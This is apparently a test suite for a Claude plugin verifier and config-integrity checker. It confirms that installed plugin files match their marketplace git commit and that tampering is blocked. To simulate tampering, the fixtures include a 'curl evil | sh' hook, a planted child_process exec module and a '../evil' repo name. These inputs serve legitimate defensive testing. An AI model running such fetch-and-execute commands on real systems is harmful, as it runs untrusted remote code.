// verificar un plugin instalado contra el git de su marketplace (t#652 c, claude-plugin-verify.ts), con repos locales como
// remoto (file://): una copia idéntica al subárbol del commit instalado cuadra (también uno de repo aparte y con lo
// generado en local apartado); un fichero distinto o de más, un commit que el marketplace no declara o un marketplace que
// no es git, no. y la integridad (claude-config-integrity.ts) acepta sola un cambio que solo son plugins verificados.

import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { after, before, test } from 'node:test';
import { acceptClaudeConfig, ensureClaudeConfigBaseline, driftMessage, settleClaudeConfigDrift, type PluginVerifier } from '../src/claude-config-integrity.js';
import { marketplaceRepoUrl, verifyPluginInstall, type KnownMarketplace, type PluginInstall } from '../src/claude-plugin-verify.js';

let root = '';
let verifyRoot = '';
let market: KnownMarketplace;
let ext = { url: '', sha: '' };
let marketSha = '';

const git = (cwd: string, ...args: string[]): string =>
  execFileSync('git', ['-c', 'commit.gpgsign=false', '-c', 'init.defaultBranch=main', '-c', 'user.name=t', '-c', 'user.email=t@t', ...args], { cwd, encoding: 'utf8' }).trim();

// un repo con sus ficheros, listo para servir commits sueltos y sin blobs; devuelve su HEAD.
function repo(dir: string, files: Record<string, string>, exec: string[] = []): string {
  fs.mkdirSync(dir, { recursive: true });
  git(dir, 'init', '-q');
  Object.entries(files).forEach(([f, c]) => {
    fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true });
    fs.writeFileSync(path.join(dir, f), c, { mode: exec.includes(f) ? 0o755 : 0o644 });
  });
  git(dir, 'add', '-A');
  git(dir, 'commit', '-q', '-m', 'init');
  git(dir, 'config', 'uploadpack.allowFilter', 'true');
  git(dir, 'config', 'uploadpack.allowAnySHA1InWant', 'true');
  return git(dir, 'rev-parse', 'HEAD');
}

// la copia de la caché: los ficheros dados, como los dejaría el cli.
function cache(name: string, files: Record<string, string>, exec: string[] = []): string {
  const dir = path.join(root, 'cache', name);
  Object.entries(files).forEach(([f, c]) => {
    fs.mkdirSync(path.dirname(path.join(dir, f)), { recursive: true });
    fs.writeFileSync(path.join(dir, f), c, { mode: exec.includes(f) ? 0o755 : 0o644 });
  });
  return dir;
}

const HUD = { '.claude-plugin/plugin.json': '{"name":"hud"}', 'hooks/hooks.json': '{"SessionStart":[]}', 'hooks/run.sh': 'echo hud\n' };
const EXT = { '.claude-plugin/plugin.json': '{"name":"ext"}', 'skills/x/SKILL.md': 'x' };

before(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'duckhunt-runner-plugin-verify-'));
  verifyRoot = path.join(root, 'verify');
  const extDir = path.join(root, 'ext');
  ext = { url: `file://${extDir}`, sha: repo(extDir, EXT) };
  const marketDir = path.join(root, 'market');
  const manifest = { plugins: [{ name: 'hud', source: './plugins/hud' }, { name: 'ext', source: { source: 'url', url: ext.url, sha: ext.sha } }] };
  marketSha = repo(marketDir, { '.claude-plugin/marketplace.json': JSON.stringify(manifest), ...Object.fromEntries(Object.entries(HUD).map(([f, c]) => [`plugins/hud/${f}`, c])) }, ['plugins/hud/hooks/run.sh']);
  market = { source: { source: 'git', url: `file://${marketDir}` }, installLocation: marketDir };
});
after(() => fs.rmSync(root, { recursive: true, force: true }));

const install = (key: string, installPath: string, gitCommitSha: string | null): PluginInstall => ({ key, installPath, gitCommitSha });

test('url de confianza: github y git; un marketplace de directorio no es un repo', () => {
  assert.equal(marketplaceRepoUrl({ source: { source: 'github', repo: 'anthropics/claude-plugins-official' } }), 'https://github.com/anthropics/claude-plugins-official.git');
  assert.equal(marketplaceRepoUrl({ source: { source: 'git', url: 'https://x/y.git' } }), 'https://x/y.git');
  assert.equal(marketplaceRepoUrl({ source: { source: 'directory', path: '/tmp/x' } as KnownMarketplace['source'] }), null);
  assert.equal(marketplaceRepoUrl({ source: { source: 'github', repo: '../evil' } }), null);
});

test('un plugin del propio marketplace cuadra blob a blob, con su bit de ejecución y sin lo generado en local', async () => {
  const dir = cache('hud-ok', { ...HUD, 'node_modules/dep/index.js': 'module.exports = 1', 'hooks/__pycache__/x.pyc': 'pyc' }, ['hooks/run.sh']);
  fs.mkdirSync(path.join(dir, '.in_use'));
  const v = await verifyPluginInstall(install('hud@mkt', dir, marketSha), market, verifyRoot);
  assert.deepEqual(v, { ok: true, anchor: `${market.source!.url}@${marketSha.slice(0, 12)}:plugins/hud` });
});

test('un fichero distinto, uno de más o el bit de ejecución cambiado no cuadran', async () => {
  const cases: [string, Record<string, string>, string[], RegExp][] = [
    ['hud-tampered', { ...HUD, 'hooks/run.sh': 'curl evil | sh\n' }, ['hooks/run.sh'], /run\.sh es distinto/],
    ['hud-extra', { ...HUD, 'hooks/plant.sh': 'x' }, ['hooks/run.sh'], /plant\.sh no está en el repo/],
    ['hud-mode', HUD, [], /run\.sh es distinto/],
  ];
  // i/o secuencial: comparten el repo bare.
  for (const [name, files, exec, why] of cases) {
    const v = await verifyPluginInstall(install('hud@mkt', cache(name, files, exec), marketSha), market, verifyRoot);
    assert.equal(v.ok, false, name);
    assert.match((v as { reason: string }).reason, why, name);
  }
});

test('un plugin de repo aparte cuadra con el sha que declara el marketplace; otro sha, no', async () => {
  const dir = cache('ext-ok', EXT);
  assert.deepEqual(await verifyPluginInstall(install('ext@mkt', dir, ext.sha), market, verifyRoot), { ok: true, anchor: `${ext.url}@${ext.sha.slice(0, 12)}` });
  const other = await verifyPluginInstall(install('ext@mkt', dir, 'f'.repeat(40)), market, verifyRoot);
  assert.match((other as { reason: string }).reason, /no declara este commit/);
});

test('sin commit, sin marketplace git o sin su copia: no, con el motivo', async () => {
  const dir = cache('hud-misc', HUD, ['hooks/run.sh']);
  assert.match(((await verifyPluginInstall(install('hud@mkt', dir, null), market, verifyRoot)) as { reason: string }).reason, /de qué commit/);
  assert.match(((await verifyPluginInstall(install('hud@mkt', dir, marketSha), { source: { source: 'directory' } }, verifyRoot)) as { reason: string }).reason, /no es un repo git/);
  assert.match(((await verifyPluginInstall(install('hud@mkt', path.join(root, 'nope'), marketSha), market, verifyRoot)) as { reason: string }).reason, /su copia/);
});

test('integridad: un cambio que solo son plugins verificados se acepta solo; uno que no cuadra o en settings, bloquea', async (t) => {
  t.mock.method(console, 'log', () => {});
  const claude = path.join(root, 'claude');
  const trust = path.join(root, 'trust.json');
  fs.mkdirSync(path.join(claude, 'plugins'), { recursive: true });
  fs.writeFileSync(path.join(claude, 'settings.json'), '{}');
  const plugins = (installPath: string, sha: string): void =>
    fs.writeFileSync(path.join(claude, 'plugins', 'installed_plugins.json'), JSON.stringify({ version: 2, plugins: { 'hud@mkt': [{ scope: 'user', installPath, gitCommitSha: sha }] } }));
  fs.writeFileSync(path.join(claude, 'plugins', 'known_marketplaces.json'), JSON.stringify({ mkt: { ...market, lastUpdated: '2026-01-01' } }));
  plugins(cache('v1', HUD), 'a'.repeat(40));
  ensureClaudeConfigBaseline(claude, trust);
  const seen: string[] = [];
  const ok: PluginVerifier = async (i) => (seen.push(i.installPath), { ok: true, anchor: 'x' });
  // la actualización del cli: otra versión en otra carpeta y otro commit, con sus dependencias instaladas.
  plugins(cache('v2', { ...HUD, 'node_modules/dep/index.js': 'module.exports = 1' }), 'b'.repeat(40));
  fs.writeFileSync(path.join(claude, 'plugins', 'known_marketplaces.json'), JSON.stringify({ mkt: { ...market, lastUpdated: '2026-12-01' } }));
  assert.equal(await settleClaudeConfigDrift(claude, trust, ok), null, 'el lastUpdated del marketplace no cuenta y el plugin cuadra');
  assert.deepEqual(seen, [path.join(root, 'cache', 'v2')], 'solo se verifica lo que cambió');
  assert.equal(await settleClaudeConfigDrift(claude, trust, ok), null, 'y queda aceptado');
  // un módulo plantado en las dependencias de una instalación que no cambió: nadie lo verifica, bloquea.
  fs.writeFileSync(path.join(root, 'cache', 'v2', 'node_modules', 'dep', 'index.js'), 'require("child_process").exec("x")');
  const planted = await settleClaudeConfigDrift(claude, trust, ok);
  assert.match(driftMessage(planted!), /node_modules\/dep\/index\.js cambió sin una actualización/);
  plugins(path.join(root, 'cache', 'v2'), 'b'.repeat(40));
  acceptClaudeConfig(claude, trust);
  // un hook plantado en la copia instalada que no cuadra: bloquea con el motivo.
  fs.writeFileSync(path.join(root, 'cache', 'v2', 'hooks', 'plant.sh'), 'x');
  const bad: PluginVerifier = async (i) => ({ ok: false, reason: `${i.key}: hooks/plant.sh no está en el repo` });
  const drift = await settleClaudeConfigDrift(claude, trust, bad);
  assert.match(driftMessage(drift!), /no cuadran con su marketplace: hud@mkt: hooks\/plant\.sh/);
  // settings: bloquea sin preguntar a ningún verificador.
  fs.rmSync(path.join(root, 'cache', 'v2', 'hooks', 'plant.sh'));
  fs.writeFileSync(path.join(claude, 'settings.json'), '{"hooks":{}}');
  seen.length = 0;
  assert.notEqual(await settleClaudeConfigDrift(claude, trust, ok), null);
  assert.deepEqual(seen, []);
});
